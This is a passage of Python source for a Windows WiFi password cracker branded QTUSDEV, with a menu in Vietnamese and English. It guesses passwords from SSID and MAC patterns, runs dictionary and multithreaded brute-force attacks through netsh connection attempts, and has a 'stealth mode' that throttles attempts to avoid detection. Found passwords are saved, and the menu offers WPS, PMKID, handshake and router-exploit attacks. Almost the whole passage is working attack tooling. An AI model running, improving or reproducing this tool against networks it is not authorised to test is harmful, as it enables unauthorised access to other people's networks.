                mac_clean = re.sub(r'[:-]', '', bssid.upper())
                if len(mac_clean) >= 6:
                    last_6 = mac_clean[-6:]
                    mac_patterns.append(last_6)
                    mac_patterns.append(last_6.lower())
                    # Also try last 4 digits
                    if len(mac_clean) >= 4:
                        last_4 = mac_clean[-4:]
                        mac_patterns.append(last_4)
                        mac_patterns.append(last_4.lower())
        
        if base_ssid:
                # Basic variations
            base_patterns = [
                base_ssid, base_ssid.upper(), base_ssid.lower(), base_ssid.capitalize(),
            ]
            variations.update(base_patterns)
            
            # With number suffixes (0-9999)
            for i in [1, 12, 123, 1234, 12345, 123456, 1234567, 12345678, 0, 00, 000, 0000]:
                variations.update([
                    base_ssid + str(i),
                    str(i) + base_ssid,
                    base_ssid.lower() + str(i),
                    str(i) + base_ssid.lower(),
                ])
                
                # With years
            for year in [2018, 2019, 2020, 2021, 2022, 2023, 2024, 2025]:
                variations.update([
                    base_ssid + str(year),
                    str(year) + base_ssid,
                    base_ssid + str(year)[2:],  # Last 2 digits
                ])
            
            # With special characters
            for char in ['!', '@', '#', '$', '%', '&', '*', '_', '-']:
                variations.update([
                    base_ssid + char,
                    char + base_ssid,
                    base_ssid + char + "123",
                    base_ssid + char + "1234",
                ])
                
                # Prefix variations
            for prefix in ['123', '1234', 'admin', 'password', 'pass', 'wifi', 'WiFi', 'WIFI']:
                variations.update([
                    prefix + base_ssid,
                    prefix + base_ssid.lower(),
                    prefix + base_ssid.upper(),
                ])
                
                # Reversed
            variations.update([
                base_ssid[::-1],
                base_ssid[::-1] + "123",
                base_ssid[::-1] + "1234",
            ])
                
                # Leet speak variations
            leet1 = base_ssid.lower().replace('a', '@').replace('e', '3').replace('i', '1').replace('o', '0')
            leet2 = base_ssid.lower().replace('s', '5').replace('t', '7')
            leet3 = base_ssid.lower().replace('a', '4').replace('b', '8')
            variations.update([leet1, leet2, leet3])
            variations.update([leet1 + "123", leet2 + "123", leet3 + "123"])
            
            # Split SSID into words and generate combinations
            words = re.findall(r'[A-Za-z]+', ssid)
            if len(words) >= 2:
                # Combine words
                variations.update([
                    ''.join(words).lower() + "123",
                    ''.join(words).upper() + "123",
                    words[0].lower() + words[1].lower() + "123",
                ])
        
        # Add MAC-based patterns
        for mac in mac_patterns:
            variations.update([
                mac,
                mac + "123",
                mac + "1234",
                base_ssid + mac,
                mac + base_ssid,
            ])
        
        # Filter valid passwords (4-64 chars)
        return [pwd for pwd in variations if 4 <= len(pwd) <= 64]
    
    def generate_ssid_based_passwords(self, ssid):
        """Generate passwords based on SSID name (backward compatibility)"""
        network_info = {'SSID': ssid, 'BSSID': []}
        return self.generate_router_based_passwords(network_info)
    
    def try_wifi_connection(self, ssid, password, retry_count=2):
        """Try to connect to WiFi with given password (optimized with retry + stealth mode)"""
        if self.stop_cracking or self.found_password:
            return False
        
        # Apply rate limiting to avoid detection
        if self.stealth_mode:
            self.apply_rate_limiting()
            
        self.stats['current_password'] = password
        self.stats['attempts'] += 1
        
        for attempt in range(retry_count):
            try:
                # Create a unique temporary profile name to avoid conflicts
                profile_name = f"temp_{abs(hash(ssid + password)) % 100000}"
                
                # Detect authentication type and create appropriate profile
                auth_type = "WPA2PSK"  # Default
                encryption = "AES"
                
                # Create and add profile temporarily
                profile_xml = f'''<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{profile_name}</name>
    <SSIDConfig>
        <SSID>
            <name>{ssid}</name>
        </SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>auto</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>{auth_type}</authentication>
                <encryption>{encryption}</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{password}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>'''
                
                # Save profile temporarily
                profile_file = f"{profile_name}.xml"
                try:
                    with open(profile_file, 'w', encoding='utf-8') as f:
                        f.write(profile_xml)
                except:
                    continue
                
                # Execute commands with faster timeout
                add_result = subprocess.run(['netsh', 'wlan', 'add', 'profile', f'filename={profile_file}'], 
                                          capture_output=True, text=True, timeout=3, creationflags=subprocess.CREATE_NO_WINDOW if os.name == 'nt' else 0)
                
                if add_result.returncode != 0:
                    # Cleanup and retry
                    try:
                        if os.path.exists(profile_file):
                            os.remove(profile_file)
                        subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={profile_name}'], 
                                     capture_output=True, timeout=1, creationflags=subprocess.CREATE_NO_WINDOW if os.name == 'nt' else 0)
                    except:
                        pass
                    if attempt < retry_count - 1:
                        time.sleep(0.2)
                        continue
                    return False
                
                # Connect with shorter timeout
                connect_result = subprocess.run(['netsh', 'wlan', 'connect', f'name={profile_name}'], 
                                              capture_output=True, text=True, timeout=3, creationflags=subprocess.CREATE_NO_WINDOW if os.name == 'nt' else 0)
                
                # Reduced wait time - check faster - TỐI ƯU TỐC ĐỘ
                time.sleep(0.8)  # Giảm từ 1.5s xuống 0.8s để tăng tốc độ
                
                # Quick connection check
                status_result = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'], 
                                             capture_output=True, text=True, timeout=2, creationflags=subprocess.CREATE_NO_WINDOW if os.name == 'nt' else 0)
                
                # Check connection success (more reliable check)
                is_connected = (
                    f"SSID : {ssid}" in status_result.stdout and 
                    ("State : connected" in status_result.stdout or "State : connected" in status_result.stdout)
                )
                
                # Cleanup immediately
                try:
                    if os.path.exists(profile_file):
                        os.remove(profile_file)
                    subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={profile_name}'], 
                                 capture_output=True, timeout=1, creationflags=subprocess.CREATE_NO_WINDOW if os.name == 'nt' else 0)
                except:
                    pass
                
                if is_connected:
                    self.stats['successful_attempts'] += 1
                    # In safe mode, we still disconnect after testing to avoid affecting router
                    if self.safe_mode and not self.found_password:
                        # Only disconnect if we're still testing (not final connection)
                        self.safe_disconnect(ssid)
                    return True
                
                # Safe disconnect if not connected (clean up)
                if self.safe_mode:
                    self.safe_disconnect(ssid)
                
                # If not connected, try once more with slightly longer wait
                if attempt < retry_count - 1:
                    time.sleep(0.5)
                    continue
                    
            except subprocess.TimeoutExpired:
                # Cleanup on timeout
                try:
                    if 'profile_file' in locals() and os.path.exists(profile_file):
                        os.remove(profile_file)
                    if 'profile_name' in locals():
                        subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={profile_name}'], 
                                     capture_output=True, timeout=1, creationflags=subprocess.CREATE_NO_WINDOW if os.name == 'nt' else 0)
                except:
                    pass
                if attempt < retry_count - 1:
                    continue
            except Exception:
                # Cleanup on error
                try:
                    if 'profile_file' in locals() and os.path.exists(profile_file):
                        os.remove(profile_file)
                    if 'profile_name' in locals():
                        subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={profile_name}'], 
                                     capture_output=True, timeout=1, creationflags=subprocess.CREATE_NO_WINDOW if os.name == 'nt' else 0)
                except:
                    pass
                if attempt < retry_count - 1:
                    time.sleep(0.3)
                    continue
        
        return False
    
    def dictionary_attack(self, ssid, custom_wordlist=None, network_info=None, max_workers=3):
        """Enhanced dictionary attack with common passwords and parallel processing"""
        print(f"[+] Starting Dictionary Attack on: {ssid}")
        
        # Get network info if not provided
        if network_info is None:
            network_info = next((n for n in self.available_networks if n['SSID'] == ssid), {'SSID': ssid, 'BSSID': []})
        
        # Combine common passwords database with router-based variations
        router_passwords = self.generate_router_based_passwords(network_info)
        all_passwords = set(self.common_passwords_db + router_passwords)
        
        if custom_wordlist and os.path.exists(custom_wordlist):
            try:
                with open(custom_wordlist, 'r', encoding='utf-8', errors='ignore') as f:
                    custom_passwords = [line.strip() for line in f if line.strip()]
                all_passwords.update(custom_passwords)
                print(f"[+] Loaded {len(custom_passwords)} passwords from custom wordlist")
            except Exception as e:
                print(f"[-] Error loading custom wordlist: {e}")
        
        all_passwords = list(all_passwords)
        print(f"[+] Total passwords to try: {len(all_passwords):,}")
        
        # Prioritize passwords: common first, then router-based, then others
        prioritized = []
        prioritized.extend([p for p in all_passwords if p in self.common_passwords_db[:500]])
        prioritized.extend([p for p in all_passwords if p in router_passwords and p not in prioritized])
        prioritized.extend([p for p in all_passwords if p not in prioritized])
        all_passwords = prioritized
        
        # Use parallel processing for faster attempts
        if max_workers > 1 and len(all_passwords) > 50:
            print(f"[+] Using {max_workers} parallel workers for faster cracking...")
            return self._parallel_dictionary_attack(ssid, all_passwords, max_workers)
        else:
            # Sequential for small lists or when single-threaded
            for i, password in enumerate(all_passwords):
                if self.stop_cracking or self.found_password:
                    return None
                    
                if i % 10 == 0:
                    print(f"[*] Progress: {i}/{len(all_passwords)} | Attempts: {self.stats['attempts']} | Current: {password}")
                
                if self.try_wifi_connection(ssid, password):
                    return password
        
        return None
    
    def _parallel_dictionary_attack(self, ssid, passwords, max_workers):
        """Parallel dictionary attack using ThreadPoolExecutor"""
        def try_password(password):
            if self.stop_cracking or self.found_password:
                return None
            if self.try_wifi_connection(ssid, password):
                return password
            return None
        
        # Use ThreadPoolExecutor for parallel attempts
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            future_to_password = {executor.submit(try_password, pwd): pwd for pwd in passwords[:1000]}  # Limit batch size
            
            completed = 0
            for future in as_completed(future_to_password):
                if self.stop_cracking or self.found_password:
                    executor.shutdown(wait=False, cancel_futures=True)
                    return self.found_password
                
                completed += 1
                if completed % 20 == 0:
                    print(f"[*] Progress: {completed}/{min(1000, len(passwords))} | Attempts: {self.stats['attempts']}")
                
                try:
                    result = future.result(timeout=1)
                    if result:
                        self.found_password = result
                        executor.shutdown(wait=False, cancel_futures=True)
                        return result
                except Exception:
                    pass
        
        # If not found in first batch, continue sequentially with remaining
        remaining = passwords[1000:]
        for i, password in enumerate(remaining):
            if self.stop_cracking or self.found_password:
                return None
            if i % 10 == 0:
                print(f"[*] Progress: {1000 + i}/{len(passwords)} | Attempts: {self.stats['attempts']} | Current: {password}")
            if self.try_wifi_connection(ssid, password):
                return password
        
        return None
    
    def brute_force_attack(self, ssid, max_length=8, charset_type='all', max_workers=3, exact_length=None):
        """Multi-threaded brute force attack - OPTIMIZED
        Args:
            ssid: WiFi network name
            max_length: Maximum password length to try (if exact_length is None)
            charset_type: Character set to use
            max_workers: Number of parallel workers
            exact_length: If specified, only try this exact length (overrides max_length)
        """
        charset = self.charsets.get(charset_type, self.charsets['all'])
        
        print(f"[+] Starting Brute Force Attack on: {ssid}")
        print(f"[+] Character set: {charset_type} ({len(charset)} characters)")
        
        # If exact_length is specified, only try that length
        if exact_length is not None:
            lengths_to_try = [exact_length]
            print(f"[+] Exact length: {exact_length}")
        else:
            lengths_to_try = range(1, max_length + 1)
            print(f"[+] Max length: {max_length}")
        
        print(f"[+] Max workers: {max_workers}")
        
        # Try different lengths (shorter first for faster results)
        for length in lengths_to_try:
            if self.stop_cracking or self.found_password:
                return None
                
            total_combinations = len(charset) ** length
            print(f"[*] Trying length {length}... (Approx. {total_combinations:,} combinations)")
            
            # For short passwords, use parallel processing
            if max_workers > 1 and length <= 6 and total_combinations > 100:
                result = self._parallel_brute_force(ssid, charset, length, max_workers)
                if result:
                    return result
            else:
                # Sequential for very long passwords or single worker
                count = 0
                for password_chars in itertools.product(charset, repeat=length):
                    if self.stop_cracking or self.found_password:
                        return None
                        
                    password = ''.join(password_chars)
                    count += 1
                    
                    if count % 100 == 0:
                        print(f"[*] Attempts: {self.stats['attempts']} | Current: {password} | Progress: {count}/{total_combinations}")
                    
                    if self.try_wifi_connection(ssid, password):
                        return password
        
        return None
    
    def _parallel_brute_force(self, ssid, charset, length, max_workers):
        """Parallel brute force for shorter passwords"""
        def try_password(password):
            if self.stop_cracking or self.found_password:
                return None
            if self.try_wifi_connection(ssid, password):
                return password
            return None
        
        # Generate passwords in batches
        batch_size = 500
        password_generator = itertools.product(charset, repeat=length)
        
        batch = []
        for password_chars in password_generator:
            password = ''.join(password_chars)
            batch.append(password)
            
            if len(batch) >= batch_size:
                # Process batch in parallel
                with ThreadPoolExecutor(max_workers=max_workers) as executor:
                    future_to_password = {executor.submit(try_password, pwd): pwd for pwd in batch}
                    
                    for future in as_completed(future_to_password):
                        if self.stop_cracking or self.found_password:
                            executor.shutdown(wait=False, cancel_futures=True)
                            return self.found_password
                        
                        try:
                            result = future.result(timeout=0.5)
                            if result:
                                self.found_password = result
                                executor.shutdown(wait=False, cancel_futures=True)
                                return result
                        except Exception:
                            pass
                
                batch = []
        
        # Process remaining passwords
        if batch:
            with ThreadPoolExecutor(max_workers=max_workers) as executor:
                future_to_password = {executor.submit(try_password, pwd): pwd for pwd in batch}
                
                for future in as_completed(future_to_password):
                    if self.stop_cracking or self.found_password:
                        executor.shutdown(wait=False, cancel_futures=True)
                        return self.found_password
                    
                    try:
                        result = future.result(timeout=0.5)
                        if result:
                            self.found_password = result
                            executor.shutdown(wait=False, cancel_futures=True)
                            return result
                    except Exception:
                        pass
        
        return None
    
    def smart_attack(self, ssid, max_length=10, network_info=None):
        """Smart attack that combines multiple strategies efficiently - ENHANCED with Advanced Methods"""
        print(f"[+] Starting Smart Attack (Enhanced) on: {ssid}")
        
        # Get network info if not provided
        if network_info is None:
            network_info = next((n for n in self.available_networks if n['SSID'] == ssid), {'SSID': ssid, 'BSSID': []})
        
        # Phase 1: Router default passwords (NEW - highest success rate for default configs)
        print("\n[Phase 1] Router Default Passwords...")
        router_defaults = self.generate_router_default_passwords(ssid, network_info)
        for password in router_defaults[:100]:  # Top 100 defaults
            if self.stop_cracking or self.found_password:
                return None
            if self.try_wifi_connection(ssid, password):
                return password
        
        # Phase 2: MAC address based passwords (NEW - very effective)
        print("\n[Phase 2] MAC Address Based Passwords...")
        mac_passwords = self.generate_mac_based_passwords(network_info)
        for password in mac_passwords:
            if self.stop_cracking or self.found_password:
                return None
            if self.try_wifi_connection(ssid, password):
                return password
        
        # Phase 3: Ultra-quick top 50 common passwords
        print("\n[Phase 3] Ultra-quick top 50 common passwords...")
        quick_passwords = self.common_passwords_db[:50]
        for password in quick_passwords:
            if self.stop_cracking or self.found_password:
                return None
            if self.try_wifi_connection(ssid, password):
                return password
        
        # Phase 4: Router-based patterns (SSID + MAC based) - HIGH PRIORITY
        print("\n[Phase 4] Router-based patterns (SSID + MAC)...")
        router_passwords = self.generate_router_based_passwords(network_info)
        # Sort by length (shorter first - faster to try)
        router_passwords.sort(key=len)
        for password in router_passwords[:300]:  # Limit to top 300
            if self.stop_cracking or self.found_password:
                return None
            if len(password) <= max_length:
                if self.try_wifi_connection(ssid, password):
                    return password
        
        # Phase 5: Extended common passwords (51-500)
        print("\n[Phase 5] Extended common passwords (51-500)...")
        extended_passwords = self.common_passwords_db[50:500]
        for password in extended_passwords:
            if self.stop_cracking or self.found_password:
                return None
            if self.try_wifi_connection(ssid, password):
                return password
        
        # Phase 6: Advanced pattern attack (NEW)
        print("\n[Phase 6] Advanced Pattern Attack...")
        pattern_result = self.advanced_pattern_attack(ssid, network_info)
        if pattern_result:
            return pattern_result
        
        # Phase 7: Full dictionary attack with parallel processing
        print("\n[Phase 7] Full dictionary attack (parallel)...")
        result = self.dictionary_attack(ssid, network_info=network_info, max_workers=3)
        if result:
            return result
        
        # Phase 8: Targeted brute force (short passwords first)
        print("\n[Phase 8] Targeted brute force (short passwords)...")
        # Try shorter lengths first (4-6 chars)
        for length in range(4, min(max_length + 1, 7)):
            if self.stop_cracking or self.found_password:
                return None
            print(f"[*] Trying length {length} with lowercase_digits...")
            result = self.brute_force_attack(ssid, max_length=length, charset_type='lowercase_digits', max_workers=2, exact_length=length)
            if result:
                return result
        
        # Phase 9: Extended brute force if still not found
        if max_length > 6:
            print("\n[Phase 9] Extended brute force...")
            return self.brute_force_attack(ssid, max_length=min(max_length, 8), charset_type='alphanumeric', max_workers=2)
        
        return None
    
    def show_progress(self):
        """Enhanced progress display"""
        start_time = self.stats['start_time']
        while not self.stop_cracking and not self.found_password:
            elapsed = time.time() - start_time
            attempts = self.stats['attempts']
            success_rate = (self.stats['successful_attempts'] / attempts * 100) if attempts > 0 else 0
            
            speed = attempts / elapsed if elapsed > 0 else 0
            current_pwd = self.stats['current_password'][:15] + "..." if len(self.stats['current_password']) > 15 else self.stats['current_password']
            
            print(f"\r[*] Time: {elapsed:.1f}s | Attempts: {attempts} | Speed: {speed:.1f}/s | Success: {success_rate:.1f}% | Current: {current_pwd}", end='')
            time.sleep(0.5)
    
    def show_stats(self):
        """Display detailed statistics"""
        if self.stats['start_time'] and self.stats['end_time']:
            duration = self.stats['end_time'] - self.stats['start_time']
            attempts = self.stats['attempts']
            success_rate = (self.stats['successful_attempts'] / attempts * 100) if attempts > 0 else 0
            
            print(f"\n" + "="*70)
            print("[+] CRACKING STATISTICS:")
            print(f"    Total attempts: {attempts:,}")
            print(f"    Successful connections: {self.stats['successful_attempts']}")
            print(f"    Success rate: {success_rate:.2f}%")
            print(f"    Time elapsed: {duration:.2f} seconds")
            if duration > 0:
                print(f"    Attempts per second: {attempts / duration:.2f}")
            print("="*70)
    
    def save_results(self, ssid, password):
        """Save successful results to file"""
        try:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            result_line = f"{timestamp} | SSID: {ssid} | Password: {password}\n"
            
            # Check if file exists, if not add header
            file_exists = os.path.exists("wifi_cracking_results.txt")
            with open("wifi_cracking_results.txt", "a", encoding="utf-8") as f:
                if not file_exists:
                    f.write("=" * 70 + "\n")
                    f.write("WiFi Password Cracking Results\n")
                    f.write("Copyright (c) 2025 QTUSDEV\n")
                    f.write("Website: https://qtusdev.website\n")
                    f.write("Author: QTUSDEV Team\n")
                    f.write("=" * 70 + "\n\n")
                f.write(result_line)
            
            print(f"[+] Results saved to: wifi_cracking_results.txt")
        except Exception as e:
            print(f"[-] Error saving results: {e}")
    
    def run(self):
        """Enhanced main program loop"""
        self.display_banner()
        
        # Admin check
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], capture_output=True, timeout=10)
            if result.returncode != 0:
                print(f"[-] {self.get_text('admin_required', 'Vui lòng chạy với quyền Administrator!')}")
                input(f"{self.get_text('press_enter', 'Nhấn Enter để thoát...')}")
                return
        except:
            print(f"[-] {self.get_text('admin_required', 'Vui lòng chạy với quyền Administrator!')}")
            input(f"{self.get_text('press_enter', 'Nhấn Enter để thoát...')}")
            return
        
        while True:
            print("\n" + "="*60)
            print(self.get_text('menu_title', 'ADVANCED WiFi PASSWORD CRACKER - NÂNG CAO'))
            print("Copyright (c) 2025 QTUSDEV | https://qtusdev.website")
            print(self.get_text('author', 'Author: QTUSDEV Team'))
            print("="*60)
            stealth_status = self.get_text('stealth_enabled', '✅ ENABLED') if self.stealth_mode else self.get_text('stealth_disabled', '❌ DISABLED')
            safe_status = self.get_text('safe_enabled', '✅ ENABLED') if self.safe_mode else self.get_text('safe_disabled', '❌ DISABLED')
            print(f"🕵️  {self.get_text('stealth_mode', 'Stealth Mode')}: {stealth_status}")
            print(f"   - {self.get_text('mac_spoofing', 'MAC Spoofing')}: {self.get_text('active', 'Active')}")
            print(f"   - {self.get_text('rate_limiting', 'Rate Limiting')}: {self.max_attempts_per_minute} {self.get_text('attempts_per_min', 'attempts/min')}")
            timing_status = self.get_text('on', 'ON') if self.randomize_timing else self.get_text('off', 'OFF')
            print(f"   - {self.get_text('randomize_timing', 'Randomize Timing')}: {timing_status}")
            print(f"🛡️  {self.get_text('safe_mode', 'Safe Mode')}: {safe_status}")
            router_status = self.get_text('disabled', 'DISABLED') if self.safe_mode else self.get_text('enabled', 'ENABLED')
            print(f"   - {self.get_text('router_attacks', 'Router Attacks')}: {router_status}")
            disconnect_status = self.get_text('on', 'ON') if self.auto_disconnect else self.get_text('off', 'OFF')
            print(f"   - {self.get_text('auto_disconnect', 'Auto Disconnect')}: {disconnect_status}")
            print(f"   - {self.get_text('no_router_damage', 'No Router Damage')}: {self.get_text('guaranteed', 'Guaranteed')}")
            print("="*60)
            print(f"[1] {self.get_text('menu_scan', 'Quét mạng WiFi')}")
            print(f"[2] {self.get_text('menu_dict', 'Tấn công từ điển nhanh')}")
            print(f"[3] {self.get_text('menu_smart', 'Tấn công thông minh (Khuyến nghị)')}")
            print(f"[4] {self.get_text('menu_brute', 'Tấn công vũ phu đa luồng')}")
            print(f"[5] {self.get_text('menu_router', 'Tấn công mật khẩu mặc định router')}")
            print(f"[6] {self.get_text('menu_mac', 'Tấn công dựa trên địa chỉ MAC')}")
            print(f"[7] {self.get_text('menu_wps', 'Tấn công mẫu WPS PIN')}")
            print(f"[8] {self.get_text('menu_pattern', 'Tấn công mẫu nâng cao')}")
            print(f"[9] {self.get_text('menu_hybrid', 'TẤN CÔNG HYBRID (Tất cả phương pháp - Tỷ lệ thành công cao nhất)')}")
            print(f"[10] {self.get_text('menu_community', 'Tấn công mật khẩu cộng đồng (Phương pháp WiFi chùa) ⭐ MỚI')}")
            print(f"[11] {self.get_text('menu_historical', 'Tấn công mật khẩu lịch sử ⭐ MỚI')}")
            print(f"[12] {self.get_text('menu_ultimate', 'TẤN CÔNG TỐI THƯỢNG (Tỷ lệ thành công tuyệt đối) ⭐⭐ MỚI')}")
            print(f"[13] {self.get_text('menu_ai', 'Tấn công mẫu AI (Machine Learning) ⭐⭐ PHASE 2')}")
            print(f"[14] {self.get_text('menu_handshake', 'Bắt handshake & Bẻ khóa offline ⭐⭐ PHASE 2')}")
            print(f"[15] {self.get_text('menu_pmkid', 'Tấn công PMKID ⭐⭐ PHASE 2')}")
            print(f"[16] {self.get_text('menu_online_db', 'Truy vấn cơ sở dữ liệu trực tuyến ⭐ PHASE 1')}")
            print(f"[17] {self.get_text('menu_context', 'Tấn công mật khẩu nhận thức ngữ cảnh ⭐ PHASE 1')}")
            print(f"[18] {self.get_text('menu_router_exploit', 'Tấn công khai thác router ⭐ PHASE 1')}")
            print(f"[19] {self.get_text('menu_gpu', 'Tấn công tăng tốc GPU ⭐ PHASE 1')}")
            print(f"[20] {self.get_text('menu_results', 'Xem kết quả đã lưu')}")
            print(f"[21] {self.get_text('menu_language', 'Đổi ngôn ngữ')}")
            print(f"[22] {self.get_text('menu_exit', 'Thoát')}")
            
            choice = input(f"\n[?] {self.get_text('select_option', 'Chọn tùy chọn')} (1-22): ").strip()
            
            if choice == '22':
                print(self.get_text('goodbye', 'Tạm biệt!'))
                break
            
            if choice == '21':
                self.change_language()
                continue
            
            if choice == '1':
                self.get_available_networks()
                self.display_networks()
            
            elif choice in ['2', '3', '4', '5', '6', '7', '8', '9', '10', '11', '12', '13', '14', '15', '16', '17', '18', '19', '20']:
                if not self.available_networks:
                    self.get_available_networks()
                    if not self.available_networks:
                        print(f"[-] {self.get_text('no_networks', 'Không có mạng WiFi khả dụng. Vui lòng kiểm tra adapter WiFi của bạn.')}")
                        continue
                
                selected_network = self.select_network()
                if not selected_network:
                    continue
                
                ssid = selected_network['SSID']
                network_info = selected_network
                
                # Get attack parameters
                try:
                    if choice == '4':  # Brute force needs more careful configuration
                        max_length = int(input(f"[?] {self.get_text('max_length_brute', 'Nhập độ dài mật khẩu tối đa (1-8 khuyến nghị): ')}") or "6")
                        max_workers = int(input(f"[?] {self.get_text('max_threads', 'Nhập số luồng tối đa (1-3 khuyến nghị): ')}") or "2")
                        charset_choice = input(f"[?] {self.get_text('charset', 'Bộ ký tự (lowercase_digits/alphanumeric/common_special/all): ')}").strip() or "lowercase_digits"
                    elif choice in ['5', '6', '7', '8', '9', '10', '11', '12', '13', '14', '15', '16', '17', '18', '19']:
                        # Advanced attacks use default settings
                        max_length = 10
                        max_workers = 2
                    else:
                        max_length = int(input(f"[?] {self.get_text('max_length', 'Nhập độ dài mật khẩu tối đa (mặc định: 10): ')}") or "10")
                        max_workers = 1  # Dictionary attacks are more reliable single-threaded
                except ValueError:
                    max_length = 8
                    max_workers = 2
                
                # Custom wordlist option
                custom_wordlist = None
                if choice == '2':
                    wordlist_path = input(f"[?] {self.get_text('wordlist_path', 'Đường dẫn wordlist tùy chỉnh (tùy chọn): ')}").strip()
                    if wordlist_path and os.path.exists(wordlist_path):
                        custom_wordlist = wordlist_path
                    else:
                        print(f"[-] {self.get_text('wordlist_not_found', 'Không tìm thấy wordlist, sử dụng cơ sở dữ liệu tích hợp')}")
                
                # Reset stats
                self.stats = {
                    'attempts': 0, 
                    'start_time': time.time(), 
                    'end_time': None, 
                    'current_password': '',
                    'successful_attempts': 0
                }
                self.found_password = None
                self.stop_cracking = False
                
                # Start progress thread
                progress_thread = threading.Thread(target=self.show_progress, daemon=True)
                progress_thread.start()
                
                try:
                    start_time = time.time()
                    
                    # Execute selected attack method
                    if choice == '2':
                        self.found_password = self.dictionary_attack(ssid, custom_wordlist, network_info=network_info, max_workers=max_workers)
                    elif choice == '3':
                        self.found_password = self.smart_attack(ssid, max_length, network_info=network_info)
                    elif choice == '4':
                        self.found_password = self.brute_force_attack(ssid, max_length, charset_choice, max_workers)
                    elif choice == '5':
                        # Router Default Passwords Attack
                        print(f"[+] Router Default Passwords Attack on: {ssid}")
                        router_defaults = self.generate_router_default_passwords(ssid, network_info)
                        print(f"[+] Generated {len(router_defaults)} router default password candidates")
                        for password in router_defaults:
                            if self.stop_cracking or self.found_password:
                                break
                            if self.try_wifi_connection(ssid, password):
                                self.found_password = password
                                break
                    elif choice == '6':
                        # MAC Address Based Attack
                        print(f"[+] MAC Address Based Attack on: {ssid}")
                        mac_passwords = self.generate_mac_based_passwords(network_info)
                        print(f"[+] Generated {len(mac_passwords)} MAC-based password candidates")
                        for password in mac_passwords:
                            if self.stop_cracking or self.found_password:
                                break
                            if self.try_wifi_connection(ssid, password):
                                self.found_password = password
                                break
                    elif choice == '7':
                        # WPS PIN Pattern Attack
                        self.found_password = self.wps_pin_attack(ssid, network_info)
                    elif choice == '8':
                        # Advanced Pattern Attack
                        self.found_password = self.advanced_pattern_attack(ssid, network_info)
                    elif choice == '9':
                        # HYBRID ATTACK - All methods combined
                        self.found_password = self.hybrid_attack(ssid, network_info, max_length)
                    elif choice == '10':
                        # Community Password Attack (WiFi chùa method)
                        self.found_password = self.community_password_attack(ssid, network_info)
                    elif choice == '11':
                        # Historical Password Attack
                        self.found_password = self.historical_password_attack(ssid, network_info)
                    elif choice == '12':
                        # ULTIMATE ATTACK - Tỷ lệ thành công tuyệt đối
                        self.found_password = self.ultimate_attack(ssid, network_info, max_length)
                    elif choice == '13':
                        # Phase 2: AI Pattern Attack
                        self.found_password = self.ai_pattern_attack(ssid, network_info)
                    elif choice == '14':
                        # Phase 2: Handshake Capture & Offline Cracking
                        bssids = network_info.get('BSSID', [])
                        if bssids:
                            handshake_file = self.capture_handshake(ssid, bssids[0])
                            if handshake_file:
                                print(f"[+] Handshake captured. Use offline cracking:")
                                self.crack_handshake_offline(handshake_file)
                        else:
                            print("[-] No BSSID found for handshake capture")
                    elif choice == '15':
                        # Phase 2: PMKID Attack
                        self.pmkid_attack(ssid, network_info)
                    elif choice == '16':
                        # Phase 1: Online Database Query
                        online_passwords = self.query_online_database(ssid, network_info.get('BSSID', [None])[0])
                        if online_passwords:
                            print(f"[+] Found {len(online_passwords)} passwords from online database")
                            for password in online_passwords:
                                if self.stop_cracking or self.found_password:
                                    break
                                if self.try_wifi_connection(ssid, password):
                                    self.found_password = password
                                    break
                        else:
                            print("[-] No passwords found in online databases")
                    elif choice == '17':
                        # Phase 1: Context-Aware Password Attack
                        context_passwords = self.generate_context_aware_passwords(ssid, network_info)
                        print(f"[+] Generated {len(context_passwords)} context-aware passwords")
                        for password in context_passwords:
                            if self.stop_cracking or self.found_password:
                                break
                            if self.try_wifi_connection(ssid, password):
                                self.found_password = password
                                break
                    elif choice == '18':
                        # Phase 1: Router Exploit Attack
                        self.found_password = self.router_exploit_attack(ssid, network_info)
                    elif choice == '19':
                        # Phase 1: GPU-Accelerated Attack
                        self.found_password = self.gpu_accelerated_attack(ssid, network_info, max_length)
                    
                    self.stop_cracking = True
                    self.stats['end_time'] = time.time()
                    
                    if self.found_password:
                        print(f"\n\n{self.get_text('success', '🎉 THÀNH CÔNG! Đã tìm thấy mật khẩu!')}")
                        print(f"    {self.get_text('wifi', 'WiFi')}: {ssid}")
                        print(f"    {self.get_text('password', 'Mật khẩu')}: {self.found_password}")
                        print(f"    {self.get_text('time_to_crack', 'Thời gian bẻ khóa')}: {time.time() - start_time:.2f} {self.get_text('seconds', 'giây')}")
                        
                        # Save results
                        self.save_results(ssid, self.found_password)
                        # Also save to shared database for future use
                        self.save_to_database(ssid, self.found_password, network_info)
                        
                        # Auto connect
                        print(f"[+] {self.get_text('auto_connecting', 'Đang tự động kết nối WiFi...')}")
                        if self.try_wifi_connection(ssid, self.found_password):
                            print(f"[+] {self.get_text('connected', 'Đã kết nối WiFi thành công!')}")
                        else:
                            print(f"[!] {self.get_text('connect_failed', 'Mật khẩu đúng nhưng tự động kết nối thất bại')}")
                    
                    else:
                        print(f"\n\n❌ {self.get_text('not_found', 'Không tìm thấy mật khẩu cho')}: {ssid}")
                        print(f"    {self.get_text('total_time', 'Tổng thời gian')}: {time.time() - start_time:.2f} {self.get_text('seconds', 'giây')}")
                    
                    self.show_stats()
                    
                except KeyboardInterrupt:
                    self.stop_cracking = True
                    print(f"\n[!] {self.get_text('interrupted', 'Cracking interrupted by user')}")
                    self.stats['end_time'] = time.time()
                    self.show_stats()
                except Exception as e:
                    self.stop_cracking = True
                    print(f"\n[-] {self.get_text('error', 'Error during cracking')}: {e}")
                    self.stats['end_time'] = time.time()
            
            elif choice == '20':
                if os.path.exists("wifi_cracking_results.txt"):
                    print(f"\n[+] {self.get_text('saved_results', 'Kết quả đã lưu')}:")
                    print("-" * 50)
